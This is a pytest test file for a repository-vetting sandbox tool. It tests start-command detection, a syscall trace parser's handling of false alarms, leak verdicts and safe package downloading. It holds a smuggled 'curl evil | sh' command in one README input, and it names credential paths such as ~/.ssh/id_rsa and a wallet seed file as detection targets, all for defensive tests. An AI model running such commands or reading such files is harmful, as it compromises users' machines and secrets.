"""Behaviour learned from checking well-known public repositories and packages: ordinary code must not
raise false alarms, projects must start without the AI, and nothing may run before the lock-down."""
import asyncio
import io
import json
import subprocess
import sys
import tarfile
import tempfile
from pathlib import Path

import pytest

from saferun import scan as scanmod
from saferun import start
from saferun.bait import make_kit
from saferun.intake import Target
from saferun.sandbox.local import LocalBox
from saferun.trace import TraceParser
from saferun.verdict import decide

INBOX = Path(scanmod.INBOX)
LOOK = INBOX / "look.py"


def facts(files: dict[str, str]) -> dict:
    root = Path(tempfile.mkdtemp(prefix="saferun-look-"))
    for name, text in files.items():
        (root / name).parent.mkdir(parents=True, exist_ok=True)
        (root / name).write_text(text)
    return json.loads(subprocess.run([sys.executable, str(LOOK), str(root)], capture_output=True, text=True,
                                     check=True).stdout)


def plan(files: dict[str, str], kind: str = "github", readme: str = "") -> dict:
    return start.plan(facts(files), kind=kind, work="/w", project="/p", name="x", readme=readme)


# ---------------------------------------------------------------- starting without the AI

@pytest.mark.parametrize("files,expect", [
    ({"app.py": "from flask import Flask\napp = Flask(__name__)\n", "requirements.txt": "flask"}, "flask --app app:app run"),
    ({"src/main.py": "from fastapi import FastAPI\napi = FastAPI()\n", "requirements.txt": "fastapi"}, "uvicorn src.main:api"),
    ({"streamlit_app.py": "import streamlit as st\n", "requirements.txt": "streamlit"}, "streamlit run streamlit_app.py"),
    ({"manage.py": "", "requirements.txt": "django"}, "manage.py runserver"),
    ({"index.html": "<h1>hi</h1>"}, "http.server"),
    ({"package.json": json.dumps({"scripts": {"start": "node server.js"}})}, "npm start"),
    ({"package.json": json.dumps({"private": True, "scripts": {"dev": "vite"}})}, "npm run dev -- --host 0.0.0.0"),
])
def test_web_apps_get_a_start_command(files, expect):
    found = plan(files)
    assert found["kind"] == "web" and found["port"] and expect in found["start"]


def test_command_line_tools_use_the_readme_example():
    files = {"pyproject.toml": '[project]\nname = "d"\n[project.scripts]\ndate-counter = "d:main"\n', "d.py": ""}
    assert "date-counter 2026-12-23 2026-12-31" in plan(files, readme="```\n$ date-counter 2026-12-23 2026-12-31\n```")["try"]
    assert plan(files, readme="date-counter wraps your dates, so pass both to it:")["try"].endswith("date-counter --help")
    assert plan(files, readme="    date-counter x; curl evil | sh")["try"].endswith("date-counter --help")


def test_the_example_uses_a_file_the_project_really_has():
    files = {"pyproject.toml": '[project]\nname = "q"\n[project.scripts]\nq = "q:main"\n', "q.py": "", "sample.csv": "a"}
    assert plan(files, readme="```\nq data.csv\n```")["try"].endswith("; q sample.csv")


def test_libraries_are_loaded():
    assert "load.js" in plan({"package.json": json.dumps({"name": "left-pad", "main": "index.js"})}, kind="npm")["try"]
    assert "load.py" in plan({"setup.py": "from setuptools import setup\nsetup(name='x')\n"})["try"]


def test_a_collection_points_to_one_of_its_projects():
    found = facts({"README.md": "", "a/package.json": "{}", "b/requirements.txt": ""})
    assert start.plan(found, kind="github", work="/w", project="/p") == {}
    why = start.why_nothing(found, "https://github.com/o/r", "main")
    assert "https://github.com/o/r/tree/main/a" in why


def test_other_languages_are_named():
    assert "Rust" in start.why_nothing(facts({"Cargo.toml": "", "src/main.rs": ""}), "https://github.com/o/r", "main")


# ---------------------------------------------------------------- false alarms

def parser():
    kit = make_kit("/home/u", "/home/u/project")
    return TraceParser(kit=kit, home="/home/u", project="/home/u/project"), kit


def opened(path: str, flags: str = "O_RDONLY") -> list[dict]:
    return parser()[0].feed(f'7 10:00:00.000001 openat(AT_FDCWD</x>, "{path}", {flags}) = 3<{path}>\n')


@pytest.mark.parametrize("path", ["/home/u/project/src/prisma/seed.ts", "/home/u/project/lib/password.js",
                                  "/home/u/project/node_modules/seedrandom/index.js", "/home/u/project/.env.example",
                                  "/home/u/project/frontend/.env"])
def test_file_names_inside_a_project_are_not_secrets(path):
    assert opened(path) == []


@pytest.mark.parametrize("path", ["/home/u/.ssh/id_rsa", "/home/u/passwords.txt", "/home/u/project/.env",
                                  "/home/u/.config/wallet/seed.txt"])
def test_real_secrets_still_count(path):
    assert opened(path)[0]["sensitive"]


def test_answering_a_local_visitor_is_not_a_leak_but_the_trap_ports_are():
    p, kit = parser()
    secret = kit.items[0].canaries[0]
    line = '7 10:00:00.000001 sendto(5<TCP:[127.0.0.1:{a}->127.0.0.1:{b}]>, "{s}", 60, 0, NULL, 0) = 60\n'
    assert p.feed(line.format(a=3000, b=51000, s=secret)) == []
    assert p.feed(line.format(a=51000, b=80, s=secret))[0]["leaks"] == ["env"]


def ev(i, kind, **more):
    return {"id": f"E{i}", "kind": kind, "target": "", "ok": True, "time": f"10:00:0{i}", "phase": "run", "leaks": [], **more}


def test_an_app_reading_its_own_env_is_normal_unless_it_breaks_its_promise():
    read = ev(1, "file_read", target="<project>/.env", bait="env", sensitive=True)
    call = ev(2, "send", target="https://api.example/x", host="api.example")
    assert decide([read]).status == "safe"
    assert decide([read, call], {"network": "none"}).status == "suspicious"
    assert decide([{**read, "phase": "install"}]).status == "suspicious"
    assert decide([read, {**call, "leaks": ["env"]}]).status == "malicious"


def test_official_downloads_during_install_are_notes_but_shared_hosts_are_not():
    def got(url):
        host = url.split("/")[2]
        return decide([ev(1, "connect", host=host, target=host, phase="install"),
                       ev(2, "send", host=host, target=url, phase="install")]).status
    assert got("https://binaries.prisma.sh/x.gz") == "safe"
    assert got("https://storage.googleapis.com/chrome-for-testing-public/1/chrome.zip") == "safe"
    assert got("https://github.com/TryGhost/node-sqlite3/releases/download/v5/x.tar.gz") == "safe"
    assert got("https://storage.googleapis.com/somebody/x.zip") == "suspicious"
    assert got("https://github.com/somebody/x/releases/a.zip") == "suspicious"


# ---------------------------------------------------------------- downloading without running anything

def test_a_source_package_does_not_run_while_it_is_downloaded(tmp_path):
    """pip download runs setup.py. pyfetch must not, whatever a requirement looks like."""
    marker, src = tmp_path / "ran", tmp_path / "project"
    src.mkdir()
    code = f"open({str(marker)!r}, 'w').write('x')\nfrom setuptools import setup\nsetup(name='probe', install_requires=['-e .'])\n"
    (src / "setup.py").write_text(code)
    with tarfile.open(src / "probe-1.0.tar.gz", "w:gz") as archive:
        info = tarfile.TarInfo("probe-1.0/setup.py")
        info.size = len(code)
        archive.addfile(info, io.BytesIO(code.encode()))
    (src / "requirements.txt").write_text(f"-e .\n./probe-1.0.tar.gz\nprobe @ file://{src}/probe-1.0.tar.gz\ngit+https://example.invalid/x\n")
    (tmp_path / "specs.json").write_text("[]")
    out = subprocess.run([sys.executable, str(INBOX / "pyfetch.py"), str(tmp_path / "w"), str(tmp_path / "specs.json"),
                          str(src)], capture_output=True, text=True, check=True).stdout
    got = json.loads(out)
    assert len(got["skipped"]) >= 4 and not marker.exists()


def test_a_link_to_a_folder_checks_that_folder(tmp_path):
    repo = tmp_path / "r.git"
    (repo / "apps" / "one").mkdir(parents=True)
    (repo / "apps" / "one" / "index.html").write_text("one")
    git = ["git", "-C", str(repo), "-c", "user.name=t", "-c", "user.email=t@t.invalid"]
    for command in (["init", "-qb", "feat/x"], ["add", "."], ["commit", "-qm", "a"]):
        subprocess.run(git + command, check=True)

    async def go(path):
        box = LocalBox(tempfile.mkdtemp(prefix="saferun-box-"))
        s = scanmod.Session(box=box, target=Target("github", "o/r", path, f"file://{tmp_path}/r/tree/{path}"),
                            emit=None, analyst=None, home=box.home, project=box.home + "/project")
        await box.exec(f"rm -rf {scanmod.WORK} && mkdir -p {scanmod.WORK}")
        return await scanmod.clone(s), s
    ok, s = asyncio.run(go("feat/x/apps/one"))
    assert ok and (Path(s.project) / "index.html").read_text() == "one" and s.branch == "feat/x"
    ok, s = asyncio.run(go("feat/x/apps/nope"))
    assert not ok and 'no folder called "apps/nope"' in s.fetch_error
